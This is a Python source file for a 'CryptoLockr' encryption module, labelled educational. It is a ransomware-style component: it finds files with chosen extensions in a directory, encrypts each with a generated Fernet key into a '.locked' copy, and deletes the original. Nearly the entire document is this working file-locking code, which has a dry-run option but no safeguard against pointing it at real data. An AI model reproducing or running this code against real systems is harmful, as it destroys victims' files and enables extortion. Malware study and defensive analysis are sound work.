"""
CryptoLockr Encryption Module

This module handles file encryption using Fernet symmetric encryption.
For educational purposes only.
"""

import os
from pathlib import Path
from typing import List, Tuple
from cryptography.fernet import Fernet


class FileEncryptor:
    """Handles file encryption operations."""
    
    def __init__(self):
        """Initialize the FileEncryptor with a new encryption key."""
        self.key = Fernet.generate_key()
        self.cipher = Fernet(self.key)
    
    def save_key(self, key_file: str = "encryption_key.key") -> None:
        """
        Save the encryption key to a file.
        
        Args:
            key_file: Path to save the encryption key
        """
        with open(key_file, 'wb') as f:
            f.write(self.key)
        print(f"[+] Encryption key saved to: {key_file}")
        print(f"[!] KEEP THIS KEY SAFE - You will need it to decrypt files!")
    
    def find_target_files(self, extensions: List[str], directory: str = ".") -> List[Path]:
        """
        Find all files with specified extensions in the directory.
        
        Args:
            extensions: List of file extensions to target (without dots)
            directory: Directory to search (default: current directory)
            
        Returns:
            List of Path objects for matching files
        """
        target_files = []
        dir_path = Path(directory)
        
        for ext in extensions:
            # Ensure extension doesn't have a leading dot
            ext = ext.lstrip('.')
            # Find all files with this extension
            target_files.extend(dir_path.glob(f"*.{ext}"))
        
        # Filter out already encrypted files
        target_files = [f for f in target_files if not f.suffix == '.locked']
        
        return sorted(target_files)
    
    def encrypt_file(self, file_path: Path) -> Tuple[bool, str]:
        """
        Encrypt a single file.
        
        Args:
            file_path: Path to the file to encrypt
            
        Returns:
            Tuple of (success: bool, message: str)
        """
        try:
            # Read the original file
            with open(file_path, 'rb') as f:
                file_data = f.read()
            
            # Encrypt the data
            encrypted_data = self.cipher.encrypt(file_data)
            
            # Write encrypted data to new file with .locked extension
            encrypted_path = file_path.with_suffix(file_path.suffix + '.locked')
            with open(encrypted_path, 'wb') as f:
                f.write(encrypted_data)
            
            # Remove the original file
            os.remove(file_path)
            
            return True, f"Encrypted: {file_path.name} -> {encrypted_path.name}"
        
        except Exception as e:
            return False, f"Failed to encrypt {file_path.name}: {str(e)}"
    
    def encrypt_files(self, extensions: List[str], directory: str = ".", dry_run: bool = False) -> dict:
        """
        Encrypt all files with specified extensions in the directory.
        
        Args:
            extensions: List of file extensions to target
            directory: Directory to search
            dry_run: If True, only simulate the operation
            
        Returns:
            Dictionary with operation statistics
        """
        target_files = self.find_target_files(extensions, directory)
        
        results = {
            'total': len(target_files),
            'successful': 0,
            'failed': 0,
            'messages': []
        }
        
        if len(target_files) == 0:
            results['messages'].append(f"[!] No files found with extensions: {', '.join(extensions)}")
            return results
        
        print(f"\n[*] Found {len(target_files)} file(s) to encrypt")
        
        if dry_run:
            print("[*] DRY RUN MODE - No files will be encrypted")
            for file_path in target_files:
                print(f"    Would encrypt: {file_path.name}")
                results['messages'].append(f"Would encrypt: {file_path.name}")
            return results
        
        # Actual encryption
        for file_path in target_files:
            success, message = self.encrypt_file(file_path)
            results['messages'].append(message)
            print(f"    {message}")
            
            if success:
                results['successful'] += 1
            else:
                results['failed'] += 1
        
        return results
